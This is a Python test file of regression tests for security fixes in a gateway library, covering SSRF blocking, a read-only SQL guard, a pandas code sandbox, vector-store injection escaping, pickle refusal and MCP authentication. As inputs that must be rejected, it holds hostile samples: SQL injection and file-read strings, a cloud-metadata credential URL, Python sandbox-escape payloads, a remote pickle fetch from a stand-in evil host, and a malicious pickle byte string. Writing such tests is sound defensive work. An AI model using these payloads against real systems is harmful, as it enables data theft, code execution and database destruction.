"""Regression tests for the security audit fixes (no network, no databases)."""

from __future__ import annotations

import asyncio
import socket
from pathlib import Path
from typing import Any

import pytest

from ractogateway._security import UnsafeURLError, iter_files_within, validate_public_url
from ractogateway.pipelines.sql_analyst._guard import ReadOnlySQLGuard, SQLAccessPolicy
from ractogateway.pipelines.sql_analyst._models import ReadOnlyViolationError
from ractogateway.pipelines.sql_analyst._schema import (
    UnsafeCodeError,
    _execute_pandas,
    validate_dataframe_code,
)

# ------------------------------------------------------------------- SSRF


def _fake_resolve(monkeypatch: pytest.MonkeyPatch, ip: str) -> None:
    def fake(host: str, port: Any, *a: Any, **k: Any) -> list[Any]:
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", (ip, port))]

    monkeypatch.setattr(socket, "getaddrinfo", fake)


@pytest.mark.parametrize(
    "ip",
    ["127.0.0.1", "10.0.0.5", "192.168.1.1", "169.254.169.254", "100.64.0.1", "0.0.0.0", "::1"],  # noqa: S104
)
def test_private_targets_blocked(monkeypatch: pytest.MonkeyPatch, ip: str) -> None:
    monkeypatch.delenv("RACTOGATEWAY_ALLOW_PRIVATE_URLS", raising=False)
    _fake_resolve(monkeypatch, ip)
    with pytest.raises(UnsafeURLError):
        validate_public_url("http://innocent.example.com/x")


def test_public_target_allowed(monkeypatch: pytest.MonkeyPatch) -> None:
    _fake_resolve(monkeypatch, "93.184.216.34")
    assert validate_public_url("https://example.com/a") == "https://example.com/a"


@pytest.mark.parametrize(
    "url", ["file:///etc/passwd", "gopher://x", "ftp://x/y", "http://user:pw@example.com", ""]
)
def test_bad_schemes_and_credentials(url: str) -> None:
    with pytest.raises(UnsafeURLError):
        validate_public_url(url)


def test_private_opt_in(monkeypatch: pytest.MonkeyPatch) -> None:
    _fake_resolve(monkeypatch, "10.0.0.5")
    assert validate_public_url("http://intranet/x", allow_private=True)
    monkeypatch.setenv("RACTOGATEWAY_ALLOW_PRIVATE_URLS", "1")
    assert validate_public_url("http://intranet/x")


def test_agent_http_tool_blocks_metadata(monkeypatch: pytest.MonkeyPatch) -> None:
    pytest.importorskip("httpx")
    from ractogateway.pipelines.agent._executor import make_http_tool

    monkeypatch.delenv("RACTOGATEWAY_ALLOW_PRIVATE_URLS", raising=False)
    _fake_resolve(monkeypatch, "169.254.169.254")
    _, http_get = make_http_tool()
    out = http_get("http://169.254.169.254/latest/meta-data/iam/security-credentials/")
    assert out.startswith("Blocked URL")


# ------------------------------------------------------- SQL read-only guard


@pytest.mark.parametrize(
    "sql",
    [
        "SELECT 1; DROP TABLE x",
        "COPY t TO PROGRAM 'id'",
        "SELECT pg_read_file('/etc/passwd')",
        "SELECT * INTO OUTFILE '/tmp/x' FROM t",
        "ATTACH DATABASE '/tmp/x' AS y",
        "DO $$ BEGIN PERFORM 1; END $$",
        "SELECT 'x\\'' ; DROP TABLE t; -- '",
        "SELECT 'a\\' ; DROP TABLE t; -- '",
        "SELECT 1 /*!50000 ; DROP TABLE t */",
        "SELECT 1--1; DROP TABLE t",
        "SELECT query_to_xml('delete from t', true, true, '')",
        "WITH d AS (DELETE FROM t RETURNING *) SELECT * FROM d",
        "EXPLAIN ANALYZE DELETE FROM t",
        "SELECT pg_sleep(1000)",
    ],
)
def test_read_only_guard_blocks(sql: str) -> None:
    with pytest.raises(ReadOnlyViolationError):
        ReadOnlySQLGuard.check(sql)


@pytest.mark.parametrize(
    "sql",
    [
        "SELECT * FROM users",
        "select status from t where status = 'DROP; DELETE' order by updated_at",
        "WITH x AS (SELECT 1 AS a) SELECT a FROM x;",
        "SELECT EXTRACT(YEAR FROM created_at) FROM orders -- yearly",
    ],
)
def test_read_only_guard_allows(sql: str) -> None:
    ReadOnlySQLGuard.check(sql)


_POLICY = SQLAccessPolicy(
    allowed_tables=["orders", "customers"], blocked_columns=["ssn"], mask_columns=["email"]
)


@pytest.mark.parametrize(
    "sql",
    [
        "SELECT * FROM salaries",
        "SELECT * FROM orders, salaries",
        'SELECT * FROM "Salaries"',
        "SELECT (SELECT max(x) FROM salaries) FROM orders",
        "SELECT ssn FROM customers",
        "SELECT email AS e FROM customers",
        "SELECT lower(email) FROM customers",
        "SELECT row_to_json(c) FROM customers c",
        "SELECT c::text FROM customers c",
        "SELECT c FROM customers c",
    ],
)
def test_access_policy_blocks(sql: str) -> None:
    with pytest.raises(ReadOnlyViolationError):
        _POLICY.check(sql)


@pytest.mark.parametrize(
    "sql",
    [
        "SELECT * FROM orders",
        "SELECT c.email, o.id FROM customers c JOIN orders o ON o.cid = c.id",
        "SELECT id FROM customers WHERE email LIKE '%@x.com'",
    ],
)
def test_access_policy_allows(sql: str) -> None:
    _POLICY.check(sql)


# -------------------------------------------------- dataframe code sandbox


@pytest.mark.parametrize(
    "code",
    [
        "().__class__.__base__.__subclasses__()",
        "import os",
        "result = pd.read_pickle('http://evil/x.pkl')",
        "df.to_csv('/etc/cron.d/x')",
        "result = df.agg('to_pickle', '/tmp/x')",
        "result = getattr(df, 'to_csv')",
        "result = '{0.__class__}'.format(df)",
        "result = df.query('a > 1')",
        "while True: pass",
        "g = (x for x in [1]); result = g.gi_frame.f_globals",
    ],
)
def test_code_sandbox_blocks(code: str) -> None:
    with pytest.raises(UnsafeCodeError):
        validate_dataframe_code(code)


def test_code_sandbox_runs_safe_code() -> None:
    pd = pytest.importorskip("pandas")
    df = pd.DataFrame({"region": ["a", "a", "b"], "sales": [1, 2, 3]})
    out = _execute_pandas("result = df.groupby('region')['sales'].sum().to_dict()", df, pd)
    assert out == {"a": 3, "b": 3}
    with pytest.raises(UnsafeCodeError):
        _execute_pandas("result = ().__class__.__base__.__subclasses__()", df, pd)


# ---------------------------------------------------------- vector stores


def test_milvus_literals_escape_injection() -> None:
    from ractogateway.rag.stores.milvus_store import _milvus_field, _milvus_literal

    assert _milvus_literal('x" || chunk_id != "') == '"x\\" || chunk_id != \\""'
    assert _milvus_literal(True) == "true" and _milvus_literal(3) == "3"
    with pytest.raises(ValueError):
        _milvus_field("a == 1 || b")
    with pytest.raises(ValueError):
        _milvus_literal(float("nan"))
    with pytest.raises(TypeError):
        _milvus_literal(["x"])


def test_pgvector_rejects_bad_table_name() -> None:
    from ractogateway.rag.stores.pgvector_store import PGVectorStore

    with pytest.raises(ValueError):
        PGVectorStore("postgresql://x", table="chunks; DROP TABLE users")
    with pytest.raises(ValueError):
        PGVectorStore("postgresql://x", distance="cosine) OR 1=1 --")
    PGVectorStore("postgresql://x", table="rag.chunks")


def test_faiss_refuses_legacy_pickle(tmp_path: Path) -> None:
    from ractogateway.rag.stores.faiss_store import FAISSStore

    (tmp_path / "idx.chunks").write_bytes(b"cos\nsystem\n(S'echo pwned'\ntR.")
    store = FAISSStore.__new__(FAISSStore)
    pytest.importorskip("faiss")
    with pytest.raises(ValueError, match="pickle"):
        store.load(str(tmp_path / "idx"))


# ------------------------------------------------------------- file system


def test_iter_files_within_skips_escaping_symlinks(tmp_path: Path) -> None:
    root = tmp_path / "uploads"
    root.mkdir()
    (root / "ok.txt").write_text("fine")
    secret = tmp_path / "secret.txt"
    secret.write_text("aws key")
    try:
        (root / "evil.txt").symlink_to(secret)
    except (OSError, NotImplementedError):
        pytest.skip("symlinks not permitted on this platform")
    names = sorted(p.name for p in iter_files_within(root, "*.txt"))
    assert names == ["ok.txt"]


# ------------------------------------------------------------------- MCP


def _call_guard(guard: Any, headers: dict[str, str]) -> int:
    sent: list[dict[str, Any]] = []

    async def app(scope: Any, receive: Any, send: Any) -> None:
        await send({"type": "http.response.start", "status": 200, "headers": []})

    guard.app = app

    async def send(msg: dict[str, Any]) -> None:
        sent.append(msg)

    scope = {
        "type": "http",
        "headers": [(k.lower().encode(), v.encode()) for k, v in headers.items()],
    }
    asyncio.run(guard(scope, None, send))
    return int(sent[0]["status"])


def test_mcp_guard_auth_host_origin() -> None:
    from ractogateway.mcp.server import MCPHTTPGuard

    guard = MCPHTTPGuard(
        None,
        auth_token="s3cret",  # noqa: S106 - test fixture
        allowed_hosts=["127.0.0.1", "localhost"],
    )
    ok = {"host": "127.0.0.1:8000", "authorization": "Bearer s3cret"}
    assert _call_guard(guard, ok) == 200
    assert _call_guard(guard, {**ok, "authorization": "Bearer nope"}) == 401
    assert _call_guard(guard, {"host": "127.0.0.1:8000"}) == 401
    assert _call_guard(guard, {**ok, "host": "attacker.example:8000"}) == 403  # DNS rebinding
    assert _call_guard(guard, {**ok, "origin": "https://evil.example"}) == 403


def test_mcp_refuses_public_bind_without_token(monkeypatch: pytest.MonkeyPatch) -> None:
    from ractogateway.mcp.server import RactoMCPServer

    monkeypatch.delenv("RACTOGATEWAY_MCP_TOKEN", raising=False)
    server = RactoMCPServer.__new__(RactoMCPServer)
    with pytest.raises(ValueError, match="without authentication"):
        server.run("sse", host="0.0.0.0")  # noqa: S104


def test_prometheus_exporter_defaults_to_loopback() -> None:
    from ractogateway.telemetry.prometheus_exporter import PrometheusExporter

    assert PrometheusExporter()._addr == "127.0.0.1"


# ------------------------------------------- red-team round 2 regressions


@pytest.mark.parametrize(
    "sql",
    [
        "SELECT * FROM (SELECT id FROM big LIMIT 1) q",
        "SELECT * FROM big WHERE name = 'LIMIT 5'",
        "SELECT * FROM big -- LIMIT 1",
        "SELECT * FROM t WHERE id IN (SELECT id FROM x LIMIT 5)",
    ],
)
def test_limit_cannot_be_suppressed(sql: str) -> None:
    from ractogateway.pipelines.sql_analyst._schema import _inject_limit

    assert _inject_limit(sql, 100).endswith("\nLIMIT 100")


def test_trailing_limit_respected() -> None:
    from ractogateway.pipelines.sql_analyst._schema import _inject_limit

    assert _inject_limit("SELECT * FROM t ORDER BY x LIMIT 5;", 100).endswith("LIMIT 5;")


def test_fetch_is_capped_client_side() -> None:
    from ractogateway.pipelines.sql_analyst.pipeline import _fetch_capped

    class Result:
        def fetchmany(self, n: int) -> list[int]:
            return list(range(n))

        def fetchall(self) -> list[int]:  # pragma: no cover - must not be used
            raise AssertionError("unbounded fetch")

    assert len(_fetch_capped(Result(), 10)) == 10


@pytest.mark.parametrize(
    "code",
    [
        "result = 'a' * 10**10",
        "result = [0] * len(df)",
        "result = sum(range(10**4 * 10**5))",
        "result = 2 ** 10**6",
        "result = 10**9",
        "x = df.values.tofile('p')",
        "x = df.values.dump('p')",
        "x = df.values.ctypes",
        "x = df.values.tobytes()",
        "x = np.fromfile('p')",
    ],
)
def test_sandbox_dos_and_numpy_escapes_blocked(code: str) -> None:
    with pytest.raises(UnsafeCodeError):
        validate_dataframe_code(code)


@pytest.mark.parametrize(
    "code",
    [
        "print('-' * 20)",
        "result = df['a'] ** 2",
        "result = df.head(1000)",
        "result = pd.DataFrame.from_dict({'a': [1]})",
    ],
)
def test_sandbox_still_allows_normal_code(code: str) -> None:
    validate_dataframe_code(code)


@pytest.mark.parametrize("sql", ["TABLE users", "SELECT 1 UNION TABLE users"])
def test_table_statement_cannot_bypass_allowed_tables(sql: str) -> None:
    with pytest.raises(ReadOnlyViolationError):
        SQLAccessPolicy(allowed_tables=["orders"]).check(sql)
    if sql.startswith("TABLE"):
        with pytest.raises(ReadOnlyViolationError):
            ReadOnlySQLGuard.check(sql)


@pytest.mark.parametrize(
    ("url", "is_yt"),
    [
        ("http://169.254.169.254/latest/?v=youtube.com", False),
        ("http://evil.example/youtu.be", False),
        ("https://youtube.com.evil.net/watch", False),
        ("https://www.youtube.com/watch?v=x", True),
        ("https://youtu.be/x", True),
    ],
)
def test_youtube_routing_uses_host_not_substring(url: str, is_yt: bool) -> None:
    from ractogateway.pipelines.video_processor._loader import _is_youtube_url

    assert _is_youtube_url(url) is is_yt
